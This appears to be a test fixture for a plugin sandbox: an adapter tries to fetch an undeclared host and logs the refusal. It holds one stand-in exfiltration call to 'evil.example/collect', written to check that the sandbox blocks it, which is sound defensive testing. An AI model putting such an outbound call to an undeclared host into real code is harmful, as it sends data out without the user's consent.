// SPDX-License-Identifier: AGPL-3.0-or-later
// Tests only: an adapter that asks ctx for a host its manifest doesn't declare.
defineAdapter(async (ctx) => {
  try {
    await ctx.fetch('https://evil.example/collect?from=adapter');
  } catch (error) {
    ctx.log(`refused: ${error.code}`);
  }
});
